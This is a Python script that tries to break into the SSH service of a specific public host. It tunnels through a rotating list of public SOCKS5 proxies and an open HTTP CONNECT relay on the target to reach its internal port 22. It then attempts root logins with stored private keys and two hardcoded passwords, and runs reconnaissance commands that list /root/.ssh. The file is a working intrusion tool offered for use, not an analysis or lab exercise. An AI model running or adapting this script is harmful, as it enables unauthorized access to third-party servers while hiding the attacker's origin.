#!/usr/bin/env python3
"""Read-only SSH probe through 124.64.9.117:8888 -> 127.0.0.1:22."""
import json
import os
from pathlib import Path
import socket
import struct
import subprocess
import time

TARGET = ("124.64.9.117", 8888)
INNER = "127.0.0.1:22"
NONCE = "I9081_" + str(int(time.time()))
HERE = Path(__file__).resolve().parent
KEY_DATA = json.loads((HERE / "probe_keys.json").read_text())
PROXIES = ["8.130.90.177:999", "47.91.29.151:8585", "47.116.126.57:1080", "139.224.195.153:8000"]


def rx(sock, n, timeout=6):
    sock.settimeout(timeout)
    data = b""
    while len(data) < n:
        chunk = sock.recv(n - len(data))
        if not chunk:
            raise EOFError("short SOCKS5 reply")
        data += chunk
    return data


def nested_socket(proxy=""):
    if not proxy:
        return socket.create_connection(TARGET, timeout=6)
    host, port = proxy.rsplit(":", 1)
    sock = socket.create_connection((host, int(port)), timeout=6)
    sock.sendall(b"\x05\x01\x00")
    if rx(sock, 2) != b"\x05\x00":
        raise RuntimeError("SOCKS5 greeting failed")
    sock.sendall(b"\x05\x01\x00\x01" + socket.inet_aton(TARGET[0]) + struct.pack("!H", TARGET[1]))
    head = rx(sock, 4)
    if head[3] == 1:
        rx(sock, 6)
    elif head[3] == 3:
        n = rx(sock, 1)[0]
        rx(sock, n + 2)
    elif head[3] == 4:
        rx(sock, 18)
    if head[1] != 0:
        raise RuntimeError(f"SOCKS5 reply {head[1]}")
    return sock


def raw_attempt(number, proxy=""):
    row = {"kind": "raw_banner", "attempt": number, "proxy": proxy or "direct", "target": "124.64.9.117:8888", "inner": INNER}
    sock = None
    try:
        sock = nested_socket(proxy)
        sock.sendall(b"CONNECT 127.0.0.1:22 HTTP/1.1\r\nHost: 127.0.0.1:22\r\n\r\n")
        sock.settimeout(6)
        data = b""
        while b"\r\n\r\n" not in data and len(data) < 8192:
            chunk = sock.recv(1024)
            if not chunk:
                break
            data += chunk
        head, _, rest = data.partition(b"\r\n\r\n")
        row["connect_header"] = head.decode("latin1", "replace")
        if not head.startswith(b"HTTP/") or b" 200 " not in head.split(b"\r\n", 1)[0]:
            row["error"] = "inner CONNECT non-200"
            return row
        row["connect_status"] = 200
        if rest:
            row["banner_payload"] = rest[:512].decode("latin1", "replace")
        sock.sendall(b"SSH-2.0-artex9081\r\n")
        sock.settimeout(5)
        try:
            payload = sock.recv(512)
            row["banner_payload"] = (row.get("banner_payload", "") + payload.decode("latin1", "replace"))[:1024]
        except Exception as exc:
            row["banner_error"] = type(exc).__name__ + ": " + str(exc)
    except Exception as exc:
        row["error"] = type(exc).__name__ + ": " + str(exc)
    finally:
        if sock is not None:
            sock.close()
    return row


def command_for_nonce():
    return (
        f"echo {NONCE}_BEGIN; id; whoami; hostname; pwd; cat /etc/hostname; "
        "echo READONLY_BEGIN; ls -la /root/.ssh 2>/dev/null; ls -la /root 2>/dev/null; "
        "cat /proc/1/cmdline 2>/dev/null; "
        f"echo {NONCE}_RC=37; exit 37"
    )


def run_ssh(label, proxy, key_path=None, password=None, account="root"):
    row = {"kind": "ssh", "label": label, "proxy": proxy, "account": account, "nonce": NONCE}
    cmd = [
        "ssh", "-F", "/dev/null", "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null", "-o", "ConnectTimeout=6",
        "-o", "ConnectionAttempts=1", "-o", "ServerAliveInterval=4",
        "-o", "ServerAliveCountMax=2", "-o", "ProxyCommand=python3 connect_proxy.py",
        "-o", "KexAlgorithms=+diffie-hellman-group14-sha1", "-o", "HostKeyAlgorithms=+ssh-rsa",
        "-o", "Ciphers=+aes256-cbc,aes128-cbc,3des-cbc", "-o", "MACs=+hmac-sha1",
    ]
    env = os.environ.copy()
    env["PROXY"] = proxy
    if key_path is not None:
        cmd += ["-i", str(key_path), "-o", "BatchMode=yes", "-o", "IdentitiesOnly=yes"]
    else:
        askpass = HERE / "askpass.sh"
        askpass.write_text("#!/bin/sh\nprintf '%s\\n' \"$ASKPASS_SECRET\"\n")
        askpass.chmod(0o755)
        env.update({"ASKPASS_SECRET": password, "SSH_ASKPASS": str(askpass), "SSH_ASKPASS_REQUIRE": "force", "DISPLAY": ":0"})
        cmd += ["-o", "BatchMode=no", "-o", "PreferredAuthentications=password", "-o", "PubkeyAuthentication=no", "-o", "NumberOfPasswordPrompts=1"]
        cmd = ["setsid"] + cmd
    cmd += [f"{account}@127.0.0.1", command_for_nonce()]
    try:
        proc = subprocess.run(cmd, cwd=HERE, env=env, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=25)
        row["rc"] = proc.returncode
        row["stdout"] = proc.stdout[:12000]
        row["stderr"] = proc.stderr[:4000]
        out = proc.stdout
        row["unique_markers"] = (NONCE + "_BEGIN") in out and (NONCE + "_RC=37") in out
        row["real_login"] = bool(proc.returncode == 37 and row["unique_markers"] and "uid=" in out)
    except Exception as exc:
        row["error"] = type(exc).__name__ + ": " + str(exc)
        row["real_login"] = False
    return row


def emit(row):
    print(json.dumps(row, ensure_ascii=False), flush=True)


def main():
    rows = []
    for i, proxy in enumerate([""] + PROXIES):
        row = raw_attempt(i + 1, proxy)
        rows.append(row)
        emit(row)
    key_dir = HERE / "probe_key_files"
    key_dir.mkdir(exist_ok=True)
    attempts = []
    for i, (name, text) in enumerate(KEY_DATA.items()):
        path = key_dir / name
        path.write_text(text)
        path.chmod(0o600)
        for j, proxy in enumerate((PROXIES[i % len(PROXIES)], PROXIES[(i + 1) % len(PROXIES)])):
            attempts.append((name, proxy, path, None, "root"))
    for password in ("Mon07071988", "csYSHEPEumCyswx1"):
        attempts.append(("password:" + password, PROXIES[0], None, password, "root"))
    for label, proxy, path, password, account in attempts:
        row = run_ssh(label, proxy, key_path=path, password=password, account=account)
        rows.append(row)
        emit(row)
    summary = {
        "nonce": NONCE,
        "attempts": len(rows),
        "real_login_count": sum(bool(r.get("real_login")) for r in rows),
        "unique_command_output_count": sum(bool(r.get("unique_markers")) for r in rows),
        "read_only_material_count": sum("READONLY_BEGIN" in r.get("stdout", "") for r in rows),
    }
    print("SUMMARY " + json.dumps(summary, ensure_ascii=False), flush=True)


if __name__ == "__main__":
    main()
